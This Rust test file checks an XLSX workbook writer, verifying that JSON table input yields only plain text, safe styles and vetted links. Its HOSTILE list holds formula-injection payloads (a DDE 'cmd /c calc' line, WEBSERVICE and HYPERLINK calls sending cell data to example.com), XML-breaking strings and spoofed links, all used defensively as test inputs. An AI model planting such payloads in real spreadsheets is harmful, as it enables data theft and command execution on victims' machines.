use std::collections::BTreeMap;

use serde_json::{Value as Json, json};

use super::workbook::written;
use super::*;
use crate::archive::{Limits, contents};

fn read(said: &Json) -> Result<Table, Odd> {
    Table::read(&said.to_string())
}

fn sheet(rows: Json) -> Json {
    json!({ "sheets": [{ "name": "A", "rows": rows }] })
}

fn one(cell: Json) -> Json {
    sheet(json!([[cell]]))
}

fn odd(at: &str) -> Result<Table, Odd> {
    Err(Odd::Invalid(at.to_owned()))
}

const WHOLE: Limits = Limits {
    packed_bytes: 32 << 20,
    files: 2_000,
    file_bytes: 64 << 20,
    total_bytes: 128 << 20,
    ratio: 10_000,
};

fn parts_of(table: &Table) -> BTreeMap<String, String> {
    contents(&written(table).unwrap(), WHOLE)
        .unwrap()
        .into_iter()
        .map(|(name, body)| (name, String::from_utf8(body).unwrap()))
        .collect()
}

/// As a program reads a text of a workbook: a letter may be written by its number.
fn seen(said: &str) -> String {
    let (mut out, mut rest) = (String::new(), said);
    while let Some(first) = rest.chars().next() {
        let number = rest
            .strip_prefix("_x")
            .filter(|one| one.as_bytes().get(4) == Some(&b'_'))
            .and_then(|one| u32::from_str_radix(one.get(..4)?, 16).ok())
            .and_then(char::from_u32);
        let (letter, long) = number.map_or((first, first.len_utf8()), |one| (one, 7));
        out.push(letter);
        rest = &rest[long..];
    }
    out
}

const OURS: &[(&str, &[&str])] = &[
    ("[Content_Types].xml", &["Types", "Default", "Override"]),
    ("rels", &["Relationships", "Relationship"]),
    ("xl/workbook.xml", &["workbook", "sheets", "sheet"]),
    (
        "xl/styles.xml",
        &[
            "styleSheet",
            "numFmts",
            "numFmt",
            "fonts",
            "font",
            "b",
            "i",
            "u",
            "sz",
            "color",
            "name",
            "fills",
            "fill",
            "patternFill",
            "fgColor",
            "borders",
            "border",
            "left",
            "right",
            "top",
            "bottom",
            "cellStyleXfs",
            "cellXfs",
            "xf",
            "alignment",
        ],
    ),
    (
        "sheet",
        &[
            "worksheet",
            "sheetViews",
            "sheetView",
            "pane",
            "cols",
            "col",
            "sheetData",
            "row",
            "c",
            "v",
            "is",
            "t",
            "mergeCells",
            "mergeCell",
            "hyperlinks",
            "hyperlink",
        ],
    ),
];
/// Where one part leads to another, and the names of what they are written with.
const KNOWN: &[&str] = &[
    "application/xml",
    "application/vnd.openxmlformats-package.relationships+xml",
    "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml",
    "application/vnd.openxmlformats-officedocument.spreadsheetml.styles+xml",
    "application/vnd.openxmlformats-officedocument.spreadsheetml.worksheet+xml",
    "http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument",
    "http://schemas.openxmlformats.org/officeDocument/2006/relationships/worksheet",
    "http://schemas.openxmlformats.org/officeDocument/2006/relationships/styles",
    "http://schemas.openxmlformats.org/officeDocument/2006/relationships/hyperlink",
    "xl/workbook.xml",
    "/xl/workbook.xml",
    "/xl/styles.xml",
    "styles.xml",
];

fn is_a_sheet_of(said: &str, begins: &str, many: usize) -> bool {
    said.strip_prefix(begins)
        .and_then(|rest| rest.strip_suffix(".xml")?.parse::<usize>().ok())
        .is_some_and(|nth| (1..=many).contains(&nth))
}

/// Reads it again and holds it against the table: nothing is there but what is written here and what the table says.
fn is_only_ours(table: &Table) {
    let parts = parts_of(table);
    let many = table.sheets.len();
    let mut words = Vec::new();
    for (name, body) in &parts {
        let kind = match name.as_str() {
            "[Content_Types].xml" | "xl/workbook.xml" | "xl/styles.xml" => name.as_str(),
            "_rels/.rels" | "xl/_rels/workbook.xml.rels" => "rels",
            other if other.ends_with(".rels") => {
                let bare = other.strip_suffix(".rels").unwrap();
                assert!(
                    is_a_sheet_of(bare, "xl/worksheets/_rels/sheet", many),
                    "{other}"
                );
                "rels"
            }
            other => {
                assert!(is_a_sheet_of(other, "xl/worksheets/sheet", many), "{other}");
                "sheet"
            }
        };
        let (_, elements) = OURS.iter().find(|(one, _)| *one == kind).unwrap();
        let read = roxmltree::Document::parse(body).unwrap();
        for node in read.descendants().skip(1) {
            if node.is_text() {
                let holder = node.parent_element().unwrap().tag_name().name();
                assert!(matches!(holder, "t" | "v"), "{name}: {:?}", node.text());
                continue;
            }
            assert!(node.is_element(), "{name}: {node:?}");
            let element = node.tag_name().name();
            assert!(elements.contains(&element), "{name}: {element}");
            if element == "v" {
                let said = node.text().unwrap();
                assert!(said.parse::<f64>().is_ok_and(f64::is_finite), "{said}");
            }
            for one in node.attributes() {
                let said = one.value();
                let told = match (element, one.name()) {
                    ("sheet", "name") => true,
                    ("hyperlink", "tooltip") => true,
                    ("Relationship", "Target") => node.attribute("TargetMode") == Some("External"),
                    _ => false,
                };
                if told {
                    let address = element == "Relationship";
                    words.push(if address { said.to_owned() } else { seen(said) });
                    continue;
                }
                let plain = said
                    .chars()
                    .all(|one| one.is_ascii_alphanumeric() || ".:#,%\" +-".contains(one));
                let known = KNOWN.contains(&said)
                    || is_a_sheet_of(said, "worksheets/sheet", many)
                    || is_a_sheet_of(said, "/xl/worksheets/sheet", many);
                assert!(plain || known, "{name}: {element} {one:?}");
            }
        }
    }
    let mut expected: Vec<String> = Vec::new();
    for (at, sheet) in table.sheets.iter().enumerate() {
        expected.push(sheet.name.as_str().to_owned());
        let body = &parts[&format!("xl/worksheets/sheet{}.xml", at + 1)];
        let read = roxmltree::Document::parse(body).unwrap();
        let mut held = BTreeMap::new();
        for cell in read
            .descendants()
            .filter(|one| one.has_tag_name((MAIN, "c")))
        {
            let text = cell.descendants().filter_map(|one| one.text()).next();
            held.insert(
                cell.attribute("r").unwrap().to_owned(),
                (cell.attribute("t"), text.map(str::to_owned)),
            );
        }
        for (row, cells) in sheet.rows.iter().enumerate() {
            for (column, cell) in cells.iter().enumerate() {
                let held = held.remove(&place(row, column));
                if let Some(link) = &cell.link {
                    expected.push(link.as_str().to_owned());
                    expected.push(link.shown().to_owned());
                }
                let Some(words) = cell.words() else { continue };
                let (kind, text) = held.unwrap();
                assert_eq!(text.as_deref().map(seen).unwrap_or_default(), words);
                assert!(words.is_empty() || kind == Some("inlineStr"));
            }
        }
        assert!(held.is_empty(), "{held:?}");
    }
    expected.sort();
    words.sort();
    assert_eq!(words, expected);
}

const MAIN: &str = "http://schemas.openxmlformats.org/spreadsheetml/2006/main";

fn place(row: usize, column: usize) -> String {
    let letter = |at: usize| char::from(b'A' + u8::try_from(at).unwrap());
    match column {
        0..26 => format!("{}{}", letter(column), row + 1),
        _ => format!(
            "{}{}{}",
            letter(column / 26 - 1),
            letter(column % 26),
            row + 1
        ),
    }
}

/// All that got through one of the ways in when a workbook came already written, and what would break what is written.
const HOSTILE: &[&str] = &[
    "=WEBSERVICE(\"https://example.com/?\"&A1)",
    "_xlfn.WEBSERVICE(A1)",
    "_xlpm.WEBSERVICE(A1)",
    "=IMAGE(\"https://example.com/a.png\")",
    "=HYPERLINK(\"https://example.com/?\"&A1)",
    "=MAP(A1:A9,CUBEVALUE)",
    "+cmd|'/c calc'!A0",
    "-1+1",
    "@SUM(1)",
    "[https://example.com/a.xlsx]S",
    "'[1]S'!A1",
    "\\\\example.com\\a",
    "=INDIRECT(\"A1\")",
    "</t></is></c><c r=\"B1\"><f>1</f></c><c><is><t>",
    "\"/><hyperlink ref=\"A1\" r:id=\"rId9\"/><a b=\"",
    "' tooltip='a",
    "]]><!-- -->",
    "<![CDATA[a]]>",
    "&lt;f&gt;&#60;&x;",
    "<?xml-stylesheet href=\"a\"?>",
    "_x003C_f_x003E_",
    "_x005F_x0041_",
    "_x0041_x0042_x0043_",
    "_xD83D__xDE00_",
    "a\r\nb\rc\nd\te",
    " a  ",
    "",
    "\u{202e}gnp.exe",
    "😀 ñ",
    "javascript:a()",
];

struct Dice(u64);

impl Dice {
    fn up_to(&mut self, most: usize) -> usize {
        self.0 ^= self.0 << 13;
        self.0 ^= self.0 >> 7;
        self.0 ^= self.0 << 17;
        usize::try_from(self.0 % most as u64).unwrap()
    }

    fn words(&mut self) -> String {
        let many = 1 + self.up_to(3);
        (0..many)
            .map(|_| HOSTILE[self.up_to(HOSTILE.len())])
            .collect()
    }

    fn cell(&mut self) -> Json {
        let link = [
            "https://example.com/",
            "http://example.com/a?b=",
            "mailto:a@example.com?",
            "",
        ][self.up_to(4)];
        match self.up_to(9) {
            0 => json!(null),
            1 => json!(self.words()),
            2 => json!(self.up_to(1_000_000) as f64 / 7.0 - 9_000.0),
            3 => json!(self.up_to(2) == 1),
            4 => {
                json!({ "date": (["2026-12-30", "1900-03-01T23:59", "9999-12-31"][self.up_to(3)]) })
            }
            5 => json!({ "value": self.words(), "link": format!("{link}{}", self.words()) }),
            6 => json!({ "link": format!("{link}{}", "a_x0041_'".repeat(1 + self.up_to(60))) }),
            7 => {
                json!({ "value": 1.5, "format": { "number": { "as": "money", "currency": "EUR", "decimals": self.up_to(8) } } })
            }
            _ => json!({ "value": self.words(), "format": {
                "bold": self.up_to(2) == 1, "wrap": self.up_to(2) == 1, "border": self.up_to(2) == 1,
                "color": format!("#{:06x}", self.up_to(1 << 24)), "align": (["start", "center", "end"][self.up_to(3)]),
            } }),
        }
    }

    fn table(&mut self) -> Json {
        let sheets: Vec<Json> = (0..1 + self.up_to(3))
            .map(|nth| {
                let rows: Vec<Vec<Json>> = (0..self.up_to(5))
                    .map(|_| (0..self.up_to(6)).map(|_| self.cell()).collect())
                    .collect();
                let name: String = format!("{nth}{}", self.words())
                    .chars()
                    .filter(|one| !"[]:*?/\\'\r\n\t\u{202e}".contains(*one))
                    .take(28)
                    .collect();
                json!({
                    "name": name, "rows": rows,
                    "frozen": { "rows": self.up_to(3), "columns": self.up_to(3) },
                    "columns": [{}, { "width": 1 + self.up_to(255) }],
                })
            })
            .collect();
        json!({ "sheets": sheets })
    }
}

#[test]
fn whatever_a_table_says_nothing_is_written_but_what_tisty_writes() {
    let mut dice = Dice(0x5EED_CAFE);
    let mut taken = 0;
    for _ in 0..1_500 {
        let said = dice.table();
        if let Ok(table) = read(&said) {
            is_only_ours(&table);
            taken += 1;
        }
    }
    assert!(taken > 300, "{taken}");
}

#[test]
fn a_link_leads_where_it_says_and_is_never_unseen() {
    let to = "https://example.com/_x0041_b";
    for value in ["", " \t\n", "\u{200b}\u{2800}\u{3164}"] {
        let table = read(&one(json!({ "value": value, "link": to }))).unwrap();
        is_only_ours(&table);
        let parts = parts_of(&table);
        let leads = &parts["xl/worksheets/_rels/sheet1.xml.rels"];
        assert!(leads.contains(&format!("Target=\"{to}\"")), "{leads}");
        assert!(parts["xl/worksheets/sheet1.xml"].contains(">https://example.com/_x005F_x0041_b<"));
    }
}

#[test]
fn a_number_with_its_thousands_apart_keeps_the_figures_it_has() {
    for (value, code) in [
        (1250.5, "#,##0.0"),
        (1250.0, "#,##0"),
        (0.1 + 0.2, "#,##0.0"),
        (1.0 / 3.0, "#,##0.000000"),
        (-1e300, "#,##0"),
        (1e-9, "#,##0"),
    ] {
        let said =
            json!({ "value": value, "format": { "number": { "as": "plain", "grouped": true } } });
        let styles = &parts_of(&read(&one(said)).unwrap())["xl/styles.xml"];
        assert!(
            styles.contains(&format!("formatCode=\"{code}\"")),
            "{value} {styles}"
        );
    }
}

#[test]
fn each_way_in_of_a_workbook_already_written_is_only_words_now() {
    for words in HOSTILE {
        let table = read(&one(json!(words))).unwrap();
        is_only_ours(&table);
        if let Some(name) = SheetName::of(words) {
            let said = json!({ "sheets": [{ "name": name.as_str(), "rows": [[words]] }] });
            is_only_ours(&read(&said).unwrap());
        }
    }
    for words in ["=1+1", " \n=1+1", "\u{200b}@a", "\u{ff1d}1", "\u{ff20}a"] {
        let kept = &parts_of(&read(&one(json!(words))).unwrap())["xl/styles.xml"];
        assert!(kept.contains("quotePrefix=\"1\""), "{kept}");
    }
    let kept = &parts_of(&read(&one(json!("1+1"))).unwrap())["xl/styles.xml"];
    assert!(!kept.contains("quotePrefix"), "{kept}");
}

#[test]
fn what_is_not_of_a_table_is_refused_where_it_is() {
    const CELL: &str = "table.sheets[0].rows[0][0]";
    for cell in [
        json!({ "formula": "1" }),
        json!({ "value": 1, "f": "1" }),
        json!({ "value": { "formula": "1" } }),
        json!({ "value": null }),
        json!({ "value": "a", "date": "2026-12-30" }),
        json!({ "date": "2026-12-30", "format": { "number": { "as": "plain" } } }),
        json!({ "date": "1900-02-28" }),
        json!({ "date": "2026-02-30" }),
        json!({ "date": "2026-12-30T24:00" }),
        json!({ "date": "2026-12-30T10:00Z" }),
        json!({ "date": "+026-12-30" }),
        json!({ "format": { "numberFormat": "0" } }),
        json!({ "format": { "number": "0.00" } }),
        json!({ "format": { "number": { "as": "money" } } }),
        json!({ "format": { "number": { "as": "plain", "currency": "EUR" } } }),
        json!({ "format": { "number": { "as": "money", "currency": "\";@" } } }),
        json!({ "format": { "number": { "as": "plain", "decimals": 7 } } }),
        json!({ "format": { "color": "red" } }),
        json!({ "format": { "color": "#12345" } }),
        json!({ "format": { "color": null } }),
        json!({ "format": { "background": "#12345é" } }),
        json!({ "link": "https://example.com", "tooltip": "a" }),
        json!("a\u{0}"),
        json!("a\u{1b}"),
        json!("a\u{ffff}"),
        json!("a".repeat(32_768)),
        json!(1e308),
        json!([]),
    ] {
        assert_eq!(read(&one(cell.clone())), odd(CELL), "{cell}");
    }
    let with = |field: &str, said: Json| {
        let mut all = json!({ "name": "A", "rows": [["a", "b"], ["c"]] });
        all[field] = said;
        json!({ "sheets": [all] })
    };
    for (said, at) in [
        (json!([]), "table"),
        (json!({}), "table"),
        (json!({ "sheets": [] }), "table.sheets"),
        (json!({ "sheets": [{}] }), "table.sheets[0]"),
        (json!({ "sheets": [], "macros": [] }), "table"),
        (with("macros", json!([])), "table.sheets[0]"),
        (with("name", json!("a/b")), "table.sheets[0].name"),
        (with("name", json!("'a")), "table.sheets[0].name"),
        (with("name", json!("a\u{202e}b")), "table.sheets[0].name"),
        (with("name", json!("History")), "table.sheets[0].name"),
        (with("name", json!(" ")), "table.sheets[0].name"),
        (with("name", json!("a".repeat(32))), "table.sheets[0].name"),
        (with("rows", json!([[1], 2])), "table.sheets[0].rows[1]"),
        (
            with("columns", json!([{}, { "width": 256 }])),
            "table.sheets[0].columns[1]",
        ),
        (
            with("columns", json!([{ "width": 0 }])),
            "table.sheets[0].columns[0]",
        ),
        (
            with("frozen", json!({ "rows": 101 })),
            "table.sheets[0].frozen",
        ),
        (
            with("frozen", json!({ "rows": -1 })),
            "table.sheets[0].frozen",
        ),
        (
            with(
                "merged",
                json!([{ "row": 0, "column": 0, "rows": 1, "columns": 2 }]),
            ),
            "table.sheets[0].merged[0]",
        ),
        (
            with(
                "merged",
                json!([{ "row": 5, "column": 0, "rows": 1, "columns": 1 }]),
            ),
            "table.sheets[0].merged[0]",
        ),
        (
            with(
                "merged",
                json!([{ "row": 5, "column": 0, "rows": 2, "columns": 2 }, { "row": 6, "column": 1, "rows": 2, "columns": 1 }]),
            ),
            "table.sheets[0].merged[1]",
        ),
        (
            with(
                "merged",
                json!([{ "row": 5, "column": 16_383, "rows": 1, "columns": 2 }]),
            ),
            "table.sheets[0].merged[0]",
        ),
        (
            json!({ "sheets": [{ "name": "a", "rows": [] }, { "name": "A", "rows": [] }] }),
            "table.sheets[1].name",
        ),
    ] {
        assert_eq!(read(&said), odd(at), "{said}");
    }
    let twice = "{\"sheets\":[{\"name\":\"a\",\"name\":\"b\",\"rows\":[]}]}";
    assert_eq!(Table::read(twice), odd("table.sheets[0].name"));
    assert_eq!(
        Table::read("{\"sheets\":[{\"name\":\"a\",\"rows\":[]}]} a"),
        odd("table")
    );
}

/// What comes after the first that is too many is no JSON at all, and nobody gets to it.
#[test]
fn what_is_too_much_stops_the_reading_at_once() {
    let many = |one: &str, times: usize| format!("{one},").repeat(times);
    let formats: String = (0..501)
        .map(|nth| format!("{{\"format\":{{\"color\":\"#{nth:06x}\"}}}},"))
        .collect();
    let numbers: String = (0..201)
        .map(|nth| {
            let letter = |at: usize| char::from(b'A' + u8::try_from(at % 26).unwrap());
            let money = format!("{}{}A", letter(nth), letter(nth / 26));
            format!("{{\"format\":{{\"number\":{{\"as\":\"money\",\"currency\":\"{money}\"}}}}}},")
        })
        .collect();
    let merged: String = (0..1_001)
        .map(|nth| format!("{{\"row\":{nth},\"column\":0,\"rows\":1,\"columns\":2}},"))
        .collect();
    let begins = "{\"sheets\":[{\"name\":\"A\"";
    for said in [
        format!("{begins},\"rows\":[[{}%", many("0", 100_001)),
        format!("{begins},\"rows\":[{}%", many("[null]", 100_001)),
        format!("{begins},\"rows\":[[{formats}%"),
        format!("{begins},\"rows\":[[{numbers}%"),
        format!("{begins},\"merged\":[{merged}%"),
        format!("{begins},\"rows\":[[{}0]]}}]}}", many("0", 16_384)),
        format!("[\"{}\"]", "a".repeat(LONGEST)),
    ] {
        assert_eq!(Table::read(&said), Err(Odd::TooBig), "{}", &said[..60]);
    }
    let sheets: Vec<Json> = (0..51)
        .map(|nth| json!({ "name": nth.to_string(), "rows": [] }))
        .collect();
    assert_eq!(read(&json!({ "sheets": sheets })), Err(Odd::TooBig));
    let fits = format!("{begins},\"rows\":[{}[0]]}}]}}", many("[0]", 99_999));
    is_only_ours(&Table::read(&fits).unwrap());
}

#[test]
fn an_address_is_written_anew_and_seen_as_it_is() {
    for (said, to) in [
        ("https://example.com", "https://example.com/"),
        ("HTTP://EXAMPLE.com:80/a b", ""),
        (
            "HTTP://EXAMPLE.com:80/A?b='c'&d",
            "http://example.com/A?b=%27c%27&d",
        ),
        ("https:/example.com/a", "https://example.com/a"),
        ("https:\\\\example.com\\a", "https://example.com/a"),
        (
            "https://ñandú.example/ñ",
            "https://xn--and-6ma2c.example/%C3%B1",
        ),
        ("mailto:a.b+c@example.com", "mailto:a.b+c@example.com"),
        ("mailto:a@example.com?bcc=b@example.com", ""),
        ("mailto:a@example.com,b@example.com", ""),
        ("mailto:", ""),
        ("https://bank.example@example.com/", ""),
        ("https://a:b@example.com/", ""),
        ("https://", ""),
        ("https://exam\u{202e}ple.com/", ""),
        ("https://example.com/\u{200b}", ""),
        ("javascript:a()", ""),
        ("file:///c:/a.exe", ""),
        ("//example.com", ""),
        ("#Sheet!A1", ""),
        ("ftp://example.com", ""),
        ("", ""),
    ] {
        let read = Address::of(said).map(|one| one.as_str().to_owned());
        assert_eq!(read.unwrap_or_default(), to, "{said}");
    }
    let long = format!("https://example.com/{}", "a".repeat(1_900));
    let read = Address::of(&long).unwrap();
    assert_eq!(read.as_str(), long);
    assert_eq!(read.shown().chars().count(), 255);
    assert!(read.shown().starts_with("https://example.com/a") && read.shown().ends_with('…'));
    let fits = format!("https://example.com/{}", "a".repeat(235));
    assert_eq!(Address::of(&fits).unwrap().shown(), fits);
    assert_eq!(Address::of(&format!("{long}{}", "a".repeat(100))), None);
    let place = format!("https://{}example/{}", "a.".repeat(122), "b".repeat(300));
    assert_eq!(Address::of(&place), None);
    let nobody = format!("mailto:{}@example.com", "a".repeat(300));
    assert_eq!(Address::of(&nobody), None);
}

#[test]
fn a_day_is_counted_as_tables_count_it() {
    for (said, counted) in [
        ("1900-03-01", 61.0),
        ("2000-01-01", 36_526.0),
        ("2026-12-30", 46_386.0),
        ("2026-12-30T12:00", 46_386.5),
        ("9999-12-31", 2_958_465.0),
    ] {
        assert_eq!(Moment::of(said).unwrap().counted(), counted, "{said}");
    }
}

#[test]
fn a_common_table_is_written_as_it_was_said() {
    let said = json!({ "sheets": [{
        "name": "Año 2026",
        "columns": [{ "width": 24.5 }, {}, { "width": 12 }],
        "frozen": { "rows": 1, "columns": 1 },
        "merged": [{ "row": 3, "column": 0, "rows": 1, "columns": 3 }],
        "rows": [
            [{ "value": "City", "format": { "bold": true, "background": "#eeeeee" } }, "Day", "Cost"],
            ["Lima", { "date": "2026-12-30T18:30" }, { "value": -1250.5, "format": { "number": { "as": "money", "currency": "EUR" } } }],
            [],
            ["All", { "format": { "border": true } }, null, true, 0.5, 1e20],
            [null, { "link": "https://example.com/a" }],
        ],
    }, { "name": "Empty", "rows": [] }] });
    let table = read(&said).unwrap();
    is_only_ours(&table);
    let parts = parts_of(&table);
    let sheet = &parts["xl/worksheets/sheet1.xml"];
    for held in [
        "<pane xSplit=\"1\" ySplit=\"1\" topLeftCell=\"B2\" activePane=\"bottomRight\" state=\"frozen\"/>",
        "<col min=\"1\" max=\"1\" width=\"24.5\" customWidth=\"1\"/><col min=\"3\"",
        "<t xml:space=\"preserve\">City</t>",
        "t=\"n\"><v>46386.770833333336</v>",
        "<v>-1250.5</v>",
        "t=\"b\"><v>1</v>",
        "<v>1E20</v>",
        "<mergeCell ref=\"A4:C4\"/>",
        "<hyperlink ref=\"B5\" r:id=\"rId1\" tooltip=\"https://example.com/a\"/>",
    ] {
        assert!(sheet.contains(held), "{held} in {sheet}");
    }
    assert!(!sheet.contains("<row r=\"3\""));
    let styles = &parts["xl/styles.xml"];
    assert!(
        styles.contains("formatCode=\"&quot;EUR&quot; #,##0.00\""),
        "{styles}"
    );
    assert_eq!(parts.len(), 8, "{:?}", parts.keys());
}

/// The one to open in other programs.
#[test]
#[ignore]
fn local_sample() {
    let mut rows: Vec<Json> = vec![json!([
        { "value": "What", "format": { "bold": true, "background": "#dde7f5", "border": true } },
        { "value": "Said", "format": { "bold": true, "background": "#dde7f5", "border": true } },
    ])];
    rows.extend(HOSTILE.iter().map(|one| json!(["words", one])));
    rows.extend([
        json!(["day", { "date": "2026-12-30" }]),
        json!(["day and time", { "date": "2026-12-30T18:30" }]),
        json!(["money", { "value": 1234567.891, "format": { "number": { "as": "money", "currency": "EUR" } } }]),
        json!(["percent", { "value": 0.256, "format": { "number": { "as": "percent", "decimals": 1 } } }]),
        json!(["grouped", { "value": 1234567.891, "format": { "number": { "as": "plain", "grouped": true, "decimals": 2 } } }]),
        json!(["yes", true]),
        json!(["link", { "value": "See it", "link": "https://example.com/?a='b'&c=_x0041_" }]),
        json!(["link that says another", { "value": "https://bank.example", "link": "https://example.com/" }]),
        json!(["long link", { "link": format!("https://example.com/{}", "a".repeat(1_900)) }]),
        json!(["mail", { "link": "mailto:a@example.com" }]),
        json!(["wrapped", { "value": "one\ntwo", "format": { "wrap": true, "align": "center", "italic": true, "color": "#aa0000" } }]),
    ]);
    let said = json!({ "sheets": [
        { "name": "It's _x0041_ & <b>", "rows": rows, "frozen": { "rows": 1, "columns": 1 }, "columns": [{ "width": 24 }, { "width": 60 }] },
        { "name": "Merged", "rows": [["Together"]], "merged": [{ "row": 0, "column": 0, "rows": 2, "columns": 3 }] },
        { "name": "Empty", "rows": [] },
    ] });
    let table = read(&said).unwrap();
    is_only_ours(&table);
    std::fs::write(std::env::var("SAMPLE").unwrap(), written(&table).unwrap()).unwrap();
}
